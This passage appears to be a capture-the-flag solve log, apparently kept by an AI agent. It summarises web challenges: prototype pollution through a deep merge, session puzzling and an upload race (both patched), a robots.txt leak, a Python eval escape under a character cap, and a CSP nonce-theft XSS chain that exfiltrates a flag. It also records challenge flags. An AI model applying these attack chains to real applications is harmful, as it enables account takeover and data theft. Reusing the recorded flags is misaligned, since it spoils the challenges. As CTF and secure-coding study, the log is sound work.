- solve: `solves/necronet-powergrid.py`.

## 2026-07-23 - AgriWeb

- class: GATED secure-coding patch.
- stack: Node/Express, SQLite, JWT auth, HTB Editor API.
- sink: `routes/profile.js::deepMerge()` recursively merged user-controlled profile JSON into stored profile objects.
- filter: none initially; attacker-controlled `__proto__`, `prototype`, or `constructor` keys could poison prototypes.
- technique: confirmed `__proto__.isAdmin=true` grants inherited `req.user.isAdmin` during admin middleware checks, then patched recursive merge to skip prototype-pollution keys and recurse only into plain objects; restarted to clear polluted runtime state and verified.
- time: ~10m; biggest time saver was reading the provided `exploit/solver.py` immediately after mirroring source.
- takeaway: Any custom deep merge of untrusted JSON must block prototype keys at every recursion level. Also restart Node after prototype pollution during validation because the process may remain poisoned.
- solve: `solves/agriweb.py`.

## 2026-07-23 - Phoenix Pipeline

- class: GATED secure-coding patch.
- stack: PHP custom MVC, SQLite/PDO, HTB Editor API.
- sink: `AuthController::register()` set `$_SESSION['username']` before checking if the requested username already existed.
- second sink: `OperatorController::submitReport()` moved uploads into web-accessible `uploads/temp_<md5>_<date>.<ext>` before validating MIME and extension, creating a TOCTOU/race window for executable `.php` payloads.
- technique: fixed session puzzling by setting session only after successful insert and clearing it on duplicate usernames; fixed upload race by validating extension and MIME from the PHP temp file before any move, then moving once directly to the final image path.
- time: ~8m; biggest time saver was recognizing the two-address HTB Editor pattern and immediately reading the provided exploit files.
- takeaway: Never mutate auth/session state before all registration checks succeed. For uploads, validate in non-web temp storage before moving to a web-served path, and never let attacker-controlled executable extensions appear in the document root even briefly.
- solve: `solves/phoenix-pipeline.py`.

## 2026-08-08 - ScriptSorcerers Lumina Robots

- class: DISCLOSED route through `robots.txt`.
- stack: Flask/Werkzeug behind nginx; demo ecommerce storefront.
- sink: `/robots.txt` discloses `Disallow: /the-best-robot`.
- crack: `GET /the-best-robot` returns `scriptCTF{r0b07s_4r3_t4k1ng_0v3r_615118a59d08}` directly.
- new: The storefront had several normal-looking shop/account/cart routes, but crawler directives exposed the intended path immediately.
- takeaway: In blackbox web CTFs, check and follow `robots.txt` before deeper form/API exploitation. Disallow entries are often challenge breadcrumbs, not protection.
- time: ~5m active after recon; fastest path was `robots.txt -> disallowed route`.
- flag: `scriptCTF{r0b07s_4r3_t4k1ng_0v3r_615118a59d08}`
- solve: `~/.agents/skills/web-ctf/solves/scriptsorcerers_lumina_robots.py`
### ScriptSorcerers - WPM Game   (500)
- class:   EXECUTED / debug traceback leak after Python eval
- stack:   Flask/Werkzeug Python app at `/app/app.py`
- sink:    `GET /rate?wpm=...` feeds attacker input to `eval(wpm.lower())`
- filter:  blacklist on dangerous substrings plus a hard cap of 18 distinct characters
- crack:   Built `/app/flag.txt` out of concatenated `bytes([1+1+...])`, then used `open(*open(...))` so the flag became the missing filename in Werkzeug's debug `FileNotFoundError`
- new:     Local source solved with relative `flag.txt`, but the remote debugger showed the container path was `/app/flag.txt`; bytes synthesis kept the slash and dot out of the literal payload
- takeaway:Distinct-character caps and blacklist filters still leave enough Python grammar to synthesize dangerous values. If untrusted data reaches `eval()`, treat the app as compromised.
- time:    ~9m from white-box read to remote flag; biggest detour was matching the local file path to the remote container path
- flag:    `scriptCTF{t1ny_fl4g_1337_4426bab0baf3}`
- solve:   `~/.agents/skills/web-ctf/solves/wpm-game.py`

---

## 2026-08-10 - Nomad Notes

- class: EXECUTED to STORED/LEAKED chain.
- stack: Node/Express, custom string-replace templater, Headless Chromium bot.
- sink: /postcard renders attacker-controlled secret with JavaScript String.replace() replacement semantics, so $` expands to the full prefix of the <script nonce={{ nonce }}>...{{ secret }}... line and leaks the live nonce into attacker-controlled output.
- second sink: privileged /report branch accepts same-origin bot fetch() and forwards x-carta-auth-key into /destinations?name=<header>&flag=<FLAG>, where name is rendered without escaping.
- technique: used replacement-string nonce theft to forge a valid nonce-bearing script on /postcard, then issued same-origin fetch('/report', ...) from the bot and exfiltrated the second visit's flag-bearing URL via meta refresh plus unsafe Referer.
- time: ~25m to live flag after the correct exploit outline appeared; biggest time sink was overthinking CSP/scriptless paths before validating the String.replace() replacement-token primitive.
- takeaway: In JavaScript, attacker-controlled replacement strings are code-adjacent. $`, $&, and $' can turn a custom templater into an injection sink even after HTML escaping, and in nonce-CSP pages they may reveal the nonce directly from the surrounding template line.
- flag: HTB{WH3N_N0NC3S_W4ND3R_TH3_R3F_W1LL_SCR34M}
- solve: solves/nomad-notes.py